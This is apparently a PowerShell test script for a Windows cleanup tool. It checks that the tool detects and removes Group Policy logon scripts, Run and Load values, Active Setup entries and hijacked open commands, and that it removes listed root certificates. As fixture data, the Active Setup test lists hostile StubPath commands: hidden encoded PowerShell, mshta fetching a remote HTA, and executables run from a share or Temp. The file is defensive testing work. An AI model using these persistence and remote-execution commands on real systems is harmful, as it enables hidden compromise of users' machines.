# Check of what runs at sign-in or in front of every program (CP-Extras.ps1): Group Policy scripts wherever Windows keeps them, Active
# Setup, the open commands, and of the root certificates RemoveRootCerts names.
# Run: powershell -ExecutionPolicy Bypass -File .\tests\Test-ExtrasSignIn.ps1   (no admin rights; a folder under TEMP)
param([string]$ExtrasFile = (Join-Path (Split-Path $PSScriptRoot) 'CP-Extras.ps1'))
. (Join-Path $PSScriptRoot 'Extras-Harness.ps1') -ExtrasFile $ExtrasFile
if (-not $onWindows) { return 'skipped: needs Windows paths' }
$x = 'C:\ProgramData\Example'; $gp = 'SOFTWARE\Microsoft\Windows\CurrentVersion\Group Policy'; $state = "HKLM:\$gp\State\S-1-5-21-1-2-3-1001\Scripts"

# --- Group Policy scripts
$oldWin = $env:windir; $env:windir = "$Tmp\win"; $s32 = "$Tmp\win\System32"; $dirs = "$s32\GroupPolicy\User\Scripts", "$s32\GroupPolicyUsers\S-1-5-32-545\User\Scripts", "$Tmp\sysvol\example.test\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\User\Scripts"
try {
    foreach ($d in $dirs) { $null = New-Item "$d\Logon" -ItemType Directory -Force }
    Set-Content -LiteralPath "$($dirs[0])\scripts.ini" "[Logon]`r`n0CmdLine=$x\a.cmd`r`n0Parameters=/q" -Encoding Unicode
    Set-Content -LiteralPath "$($dirs[0])\psscripts.ini" "[Logoff]`r`n0CmdLine=powershell.exe`r`n0Parameters=-File $x\c.ps1" -Encoding Unicode
    Set-Content -LiteralPath "$($dirs[1])\scripts.ini" "[Logon]`r`n0CmdLine=b.cmd`r`n0Parameters=" -Encoding Unicode; Set-Content -LiteralPath "$($dirs[1])\Logon\b.cmd" 'x'
    Set-Content -LiteralPath "$($dirs[2])\scripts.ini" "[Logon]`r`n0CmdLine=drives.cmd`r`n0Parameters=" -Encoding Unicode
    foreach ($f in "$x\a.cmd", "$x\c.ps1") { $script:Trust[$f] = 'Unsigned' }
    Add-Reg "$Hku\$gp\Scripts\Logon\0" @{ FileSysPath = "$s32\GroupPolicy\User" }; Add-Reg "$Hku\$gp\Scripts\Logon\0\0" @{ Script = "$x\a.cmd"; Parameters = '/q' }
    Add-Reg "$state\Logon\0\0" @{ Script = "$x\a.cmd"; Parameters = '/q' }
    Add-Reg "$Hku\$gp\Scripts\Logon\1" @{ FileSysPath = '\\example.test\SysVol\example.test\Policies\{1}\User' }; Add-Reg "$Hku\$gp\Scripts\Logon\1\0" @{ Script = 'drives.cmd' }
    $f = Find-Extra GpScripts
    Check ($f -match 'S-1-5-32-545.*b\.cmd') 'a script of a per-user local policy is found'
    Check (@($f -match '^Applied Logon: .*a\.cmd').Count -eq 2) 'the applied lists in the registry are read'
    function Move-ToQuarantine($p) { $script:Did.Add("file $p"); if ("$p".StartsWith($Tmp)) { Microsoft.PowerShell.Management\Remove-Item -LiteralPath $p -Recurse -Force } }
    Repair-Extra GpScripts
    Check (-not (Test-Reg "$Hku\$gp\Scripts\Logon\0\0") -and -not (Test-Reg "$state\Logon\0\0")) 'the applied lists are cleared: the script no longer runs'
    foreach ($q in "$x\a.cmd", "$x\c.ps1", "$($dirs[1])\Logon\b.cmd") { Check (Test-Did "^file $([regex]::Escape($q))$") "the script goes to quarantine: $q" }
    Check (-not (Test-Did 'powershell\.exe$')) 'PowerShell itself does not'
    Add-Reg 'HKLM:\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters' @{ SysVol = "$Tmp\sysvol" }; Repair-Extra GpScripts
    Check ((Test-Reg "$Hku\$gp\Scripts\Logon\1\0") -and [IO.File]::Exists("$($dirs[2])\scripts.ini")) 'scripts of a domain policy stay'
    Check (@(@($script:Did) -match '^! .*domain policy.*drives\.cmd').Count -eq 2 -and -not (Test-Did '^\+|^! Still')) 'and are reported'
    Check (@(Find-Extra GpScripts).Count -eq 2) 'nothing else is left'
} finally { $env:windir = $oldWin }

# --- logon script, Load and Run of an account: the value goes, and what it started unless Windows or a kept folder owns it
Reset-Test; $win = "$Hku\Software\Microsoft\Windows NT\CurrentVersion\Windows"; Add-Reg "$Hku\Environment" @{ TEMP = 'x' }; Add-Reg $win @{ Load = ''; Device = 'p' }
Check (-not (Find-Extra SignInHooks)) 'nothing on an untouched account'
Add-Reg "$Hku\Environment" @{ UserInitMprLogonScript = "$x\l.bat" }; Add-Reg $win @{ Load = 'C:\Windows\System32\calc.exe'; Run = '"C:\Work Files\r.exe" /q' }
foreach ($f in "$x\l.bat", 'C:\Windows\System32\calc.exe', 'C:\Work Files\r.exe') { $script:Trust[$f] = 'Unsigned' }
Check (@(Find-Extra SignInHooks).Count -eq 3) 'logon script, Load and Run are found'
function Test-KeptPath($p) { $p -like 'C:\Work Files\*' }; Repair-Extra SignInHooks; function Test-KeptPath($p) { $false }
Check (-not (Find-Extra SignInHooks) -and (Get-Reg "$Hku\Environment" 'TEMP') -eq 'x' -and (Get-Reg $win 'Device') -eq 'p') 'they are removed, the other values stay'
Check ((Test-Did "^file $([regex]::Escape("$x\l.bat"))$") -and -not (Test-Did '^file .*(calc|r\.exe)') -and (Test-Did '^! .*Work Files')) 'the script goes to quarantine, a program of Windows or a kept folder does not'

# --- Active Setup
Reset-Test; $as = 'Microsoft\Active Setup\Installed Components'; $enc = 'SQBFAFgAIAAxAA=='
$good = '%SystemRoot%\system32\unregmp2.exe /ShowWMP', '/UserInstall', 'U', 'C:\Windows\System32\ie4uinit.exe -UserConfig', 'C:\Windows\SysWOW64\Rundll32.exe C:\Windows\SysWOW64\mscories.dll,Install',
    '"C:\Program Files (x86)\Example\Installer\setup.exe" --configure-user-settings --system-level', '"C:\Windows\System32\rundll32.exe" "C:\Windows\System32\iesetup.dll",IEHardenAdmin', 'C:\Program Files\Example\a.exe -encoding utf8 -e "C:\Program Files\Example\b.dat"'
$bad = "$x\x.exe", "cmd.exe /c $x\x.cmd", "C:\Windows\System32\cmd.exe /c $x\x.cmd", "C:\Windows\System32\rundll32.exe $x\x.dll,Start", "powershell.exe -w hidden -enc $enc", "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -e $enc",
    'mshta.exe http://198.51.100.7/a.hta', '\\198.51.100.7\s\x.exe', 'C:\Windows\Temp\x.exe'
$i = 0; foreach ($s in $good + $bad) { $i++; Add-Reg "HKLM:\SOFTWARE\$(if ($i % 2) { 'WOW6432Node\' })$as\{$i}" @{ StubPath = $s } }
Repair-Extra ActiveSetup
$i = 0; foreach ($s in $good + $bad) { $i++; $there = Test-Reg "HKLM:\SOFTWARE\$(if ($i % 2) { 'WOW6432Node\' })$as\{$i}"; Check ($there -eq ($s -in $good)) "Active Setup, there afterwards = ${there}: $s" }

# --- open commands
Reset-Test; $cls = 'HKLM:\SOFTWARE\Classes'; $run = '"%1" %*'; $mmc = '%SystemRoot%\system32\mmc.exe "%1" %*'
$stock = @(@("$cls\.exe", '(default)', 'exefile'), @("$cls\.msc", '(default)', 'MSCFile'), @("$cls\exefile\shell\open\command", '(default)', $run), @("$cls\exefile\shell\open\command", 'IsolatedCommand', $run), @("$cls\exefile\shell\runas\command", '(default)', $run),
    @("$cls\exefile\shell\runas\command", 'IsolatedCommand', $run), @("$cls\batfile\shell\runas\command", '(default)', '%SystemRoot%\System32\cmd.exe /C "%1" %*'), @("$cls\mscfile\shell\open\command", '(default)', $mmc))
foreach ($s in $stock) { Add-Reg $s[0] @{ $s[1] = $s[2] } }; $f = Find-Extra OpenCommand; Check (-not $f) "Windows' own open commands are not found: $($f -join ' / ')"
foreach ($s in $stock) { Add-Reg $s[0] @{ $s[1] = $(if ($s[0] -match '\\\.') { 'exfile' } else { "$x\x.exe `"%1`" %*" }) } }
Add-Reg "$Hku\Software\Classes\.exe" @{ '(default)' = 'exfile'; 'Content Type' = 'x' }; Add-Reg "$Hku\Software\Classes\exefile\shell\runas\command" @{ IsolatedCommand = "$x\x.exe" }
$f = Find-Extra OpenCommand; Check ($f.Count -eq $stock.Count + 2) "every changed open command is found: $($f.Count)"
Repair-Extra OpenCommand
foreach ($s in $stock) { Check ((Get-Reg $s[0] $s[1]) -eq $s[2]) "$($s[0]) $($s[1]): expected $($s[2]), got $(Get-Reg $s[0] $s[1])" }
Check ($null -eq (Get-Reg "$Hku\Software\Classes\.exe" '(default)') -and (Get-Reg "$Hku\Software\Classes\.exe" 'Content Type') -and -not (Test-Reg "$Hku\Software\Classes\exefile\shell\runas\command")) 'the user''s own ones are gone'
Check (-not (Find-Extra OpenCommand)) 'nothing is found afterwards'

# --- root certificates
$thumb = 'A1' * 20; $other = 'B2' * 20
function Get-ChildItem { [CmdletBinding()] param([Parameter(Position = 0)]$Path) $script:Certs }
function Test-Path { [CmdletBinding()] param([Parameter(Position = 0)]$Path) [bool]@($script:Certs | Where-Object { $Path -like "*\$($_.Thumbprint)" }) }
function Remove-Item { [CmdletBinding()] param([Parameter(Position = 0)]$Path, [switch]$Force) $script:Certs = @($script:Certs | Where-Object { $Path -notlike "*\$($_.Thumbprint)" }) }
$all = $Extras; $Extras = [ordered]@{ RootCerts = $all.RootCerts }; $Cfg.Fix = @('RootCerts')
function Mount-ExtraUserHives { }; function Dismount-ExtraUserHives { }
foreach ($n in 'CN=Example Lab Root', 'CN=DigiCert Global Root G9, O=Example', 'CN=Example Education Root CA') {
    foreach ($t in $thumb, "$([char]0x200E)$($thumb.ToLower() -replace '(..)', '$1 ')") {   # as Windows' certificate window gives it
        $script:Certs = @([pscustomobject]@{ Thumbprint = $thumb; Subject = $n; NotBefore = [datetime]'2026-01-01' }, [pscustomobject]@{ Thumbprint = $other; Subject = 'CN=UCA Global G2 Root, O=UniTrust'; NotBefore = [datetime]'2016-01-01' })
        $Cfg.RemoveRootCerts = @($t); $script:Did.Clear(); Invoke-Extras
        Check (@($script:Certs).Count -eq 1 -and $script:Certs[0].Thumbprint -eq $other -and (Test-Did '^\+ Removed root')) "a listed certificate is removed whatever its name: $n" }
}
$script:Did.Clear(); Invoke-Extras; Check (-not $script:Did.Count) 'a second run says and does nothing'
$Cfg.RemoveRootCerts = @(); $script:Certs[0].Subject = 'CN=Example Education Root CA'; Check (@(& $Extras.RootCerts.Detect).Count -eq 1) 'a short CA name inside another word does not count as known'
$Cfg.RemoveRootCerts = @('A1B2'); Check ((@(& $Extras.RootCerts.Detect) -join ' ') -match "'A1B2' is not a thumbprint") 'something that is not a thumbprint is reported'
Complete-Test 'Sign-in: Group Policy scripts, Active Setup, open commands and listed root certificates'
